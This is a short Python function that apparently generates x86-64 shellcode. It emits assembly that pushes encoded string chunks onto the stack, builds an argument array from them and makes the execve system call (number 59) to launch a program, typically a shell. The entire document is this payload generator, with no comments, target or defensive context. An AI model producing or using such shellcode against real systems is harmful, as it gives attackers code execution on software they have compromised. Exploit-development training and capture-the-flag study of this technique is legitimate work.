def generate_assembly(chunks):
    asm = ""
    total_size = len(chunks) * 4
    asm += f"sub rsp, {total_size}\n"
    asm += "xor rax,rax\n"


    for i, chunk in enumerate(chunks):
        asm += f"mov eax, {chunk}\n"
        asm += f"mov dword ptr [rsp + {i*4}], eax\n"
    asm += "mov rdi, rsp\n"

    asm += "xor rdx, rdx\n"
    asm += "push rdx\n"
    asm += "lea rax, [rdi + 12]\n"
    asm += "push rax\n"
    asm += "lea rax, [rdi + 8]\n"
    asm += "push rax\n"
    asm += "push rdi\n"
    asm += "mov rsi, rsp\n"
    asm += "xor rax,rax\n"
    asm += "mov al, 59\n"
    asm += "syscall\n"
    return asm.split("\n")